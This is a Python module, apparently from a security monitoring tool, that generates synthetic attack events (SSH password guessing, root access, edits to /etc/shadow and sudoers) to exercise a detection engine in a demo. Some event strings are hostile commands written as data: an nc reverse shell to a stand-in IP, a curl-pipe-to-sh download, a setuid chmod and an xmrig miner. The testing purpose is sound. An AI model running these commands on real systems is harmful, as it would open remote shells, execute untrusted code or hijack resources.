"""Synthetic detection events for the local PC-06 demonstration."""

import time

from ..models.detection import Batch
from ..repositories import database
from ..ingestion.records import event_records
from .detection_engine import analyze

SIMULATION_AGENT_ID = "simulated-pc-06"
SIMULATION_HOSTNAME = "PC-06"
SIMULATED_ATTACKER_IP = "192.0.2.123"
SIMULATED_ATTACKER_IPS = (
    SIMULATED_ATTACKER_IP,
    "198.51.100.24",
    "203.0.113.45",
    "192.0.2.77",
    "198.51.100.88",
)
SIMULATED_TARGET_IP = "172.16.20.3"
SIMULATION_INTERVAL_SECONDS = 300

_SCENARIOS = (
    {
        "name": "SSH password guessing",
        "technique": "T1110.001 - Password Guessing",
        "attacker_ip": SIMULATED_ATTACKER_IPS[0],
        "events": tuple(
            (
                "log",
                f"Failed password for demo-user-{attempt} from {SIMULATED_ATTACKER_IPS[0]} port {2200 + attempt} ssh2",
                {},
            )
            for attempt in range(1, 6)
        ),
    },
    {
        "name": "Suspicious privileged access",
        "technique": "T1021.004 - SSH / T1548.003 - Sudo and Sudo Caching",
        "attacker_ip": SIMULATED_ATTACKER_IPS[1],
        "events": (
            (
                "log",
                f"Accepted publickey for root from {SIMULATED_ATTACKER_IPS[1]} port 2222 ssh2",
                {},
            ),
            (
                "log",
                "sudo: demo-user : TTY=pts/0 ; USER=root ; COMMAND=/usr/bin/id",
                {},
            ),
        ),
    },
    {
        "name": "Critical file changes",
        "technique": "T1098 - Account Manipulation",
        "attacker_ip": SIMULATED_ATTACKER_IPS[2],
        "events": (
            ("fim", "modified: /etc/shadow", {"file_path": "/etc/shadow", "change_type": "modified"}),
            ("fim", "created: /etc/sudoers", {"file_path": "/etc/sudoers", "change_type": "created"}),
        ),
    },
    {
        "name": "Suspicious process behavior",
        "technique": "T1059 - Command and Scripting Interpreter",
        "attacker_ip": SIMULATED_ATTACKER_IPS[3],
        "events": (
            ("process", "nc -e /bin/sh 192.0.2.123 4444", {"process_name": "nc"}),
            ("process", "curl https://example.invalid/demo.sh | sh", {"process_name": "sh"}),
        ),
    },
    {
        "name": "Persistence and resource abuse",
        "technique": "T1548.001 - Setuid and Setgid / T1496 - Resource Hijacking",
        "attacker_ip": SIMULATED_ATTACKER_IPS[4],
        "events": (
            ("process", "chmod 4755 /tmp/demo-helper", {"process_name": "chmod"}),
            ("process", "xmrig --donate-level=0", {"process_name": "xmrig"}),
        ),
    },
    {
        "name": "Unknown-source credential file access",
        "technique": "T1552.001 - Credentials In Files",
        "attacker_ip": None,
        "events": (
            ("log", "Unattributed process attempted to read /etc/shadow", {}),
        ),
    },
)


def build_simulated_batch(
    scenario_index: int, now: float | None = None
) -> tuple[Batch, str]:
    scenario = _SCENARIOS[scenario_index % len(_SCENARIOS)]
    timestamp = time.time() if now is None else now
    attacker_ip = scenario["attacker_ip"]
    attacker = attacker_ip or "unknown (source IP unavailable)"
    metadata = (
        f"SIMULATION ONLY | Scenario: {scenario['name']} | ATT&CK: {scenario['technique']} "
        f"| Attacker: {attacker} | Target: {SIMULATION_HOSTNAME} "
        f"({SIMULATED_TARGET_IP})"
    )
    events = []
    for index, (source, message, fields) in enumerate(scenario["events"]):
        log = (
            f"{message} | {metadata}"
            if source == "fim"
            else f"{metadata} | {message}"
        )
        events.append(
            {
                "source": source,
                "source_type": source,
                "platform": "linux",
                "synthetic": True,
                "log": log,
                "event_time": timestamp + index,
                "event_id": f"SIM-PC06-{scenario_index}-{index}",
                "src_ip": attacker_ip,
                "dst_ip": SIMULATED_TARGET_IP,
                "raw_event": {"simulation_only": True, "scenario": scenario["name"]},
                **fields,
            }
        )
    return (
        Batch(
            agent_id=SIMULATION_AGENT_ID,
            hostname=SIMULATION_HOSTNAME,
            events=events,
        ),
        scenario["name"],
    )


def run_simulated_attack_cycle(
    scenario_index: int, now: float | None = None
) -> dict[str, str | int | None]:
    batch, scenario_name = build_simulated_batch(scenario_index, now)
    database.touch_agent(batch.agent_id, batch.hostname)
    database.save_ingested_events(event_records(batch))
    alert_count = sum(
        analyze(batch, event, alert_sink=database.save_alert)
        for event in batch.events
    )
    return {
        "scenario": scenario_name,
        "events": len(batch.events),
        "alerts": alert_count,
        "attacker": batch.events[0].src_ip,
        "target": f"{SIMULATION_HOSTNAME} ({SIMULATED_TARGET_IP})",
    }


def scenario_count() -> int:
    return len(_SCENARIOS)
